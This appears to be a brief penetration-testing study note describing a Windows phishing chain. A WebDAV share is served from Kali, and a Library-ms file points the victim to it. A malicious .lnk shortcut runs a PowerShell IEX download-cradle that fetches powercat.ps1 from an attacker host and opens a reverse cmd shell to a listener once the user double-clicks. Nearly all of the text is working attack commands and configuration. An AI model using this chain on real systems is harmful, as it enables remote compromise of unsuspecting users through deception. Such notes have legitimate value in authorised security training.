serve a webdav, as a path for target user to access as local folder
`kali@kali:~$ wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root /home/kali/webdav/`

create a file config.Library-ms on a win host using vscode, change the IP to kali
```
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<name>@windows.storage.dll,-34582</name>
<version>6</version>
<isLibraryPinned>true</isLibraryPinned>
<iconReference>imageres.dll,-1003</iconReference>
<templateInfo>
<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
</templateInfo>
<searchConnectorDescriptionList>
<searchConnectorDescription>
<isDefaultSaveLocation>true</isDefaultSaveLocation>
<isSupported>false</isSupported>
<simpleLocation>
<url>http://192.168.119.2</url>
</simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```

create a .lnk file in win host
set the field as

```
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://192.1xx:8000/powercat.ps1'); powercat -c 192.1xx -p 8821 -e cmd
```
Of course, set httpservice on kali for user to doload the nc.exe, and set nc listener.

Wait the user douible click the .lnk file trigger the downloading and rev shell.

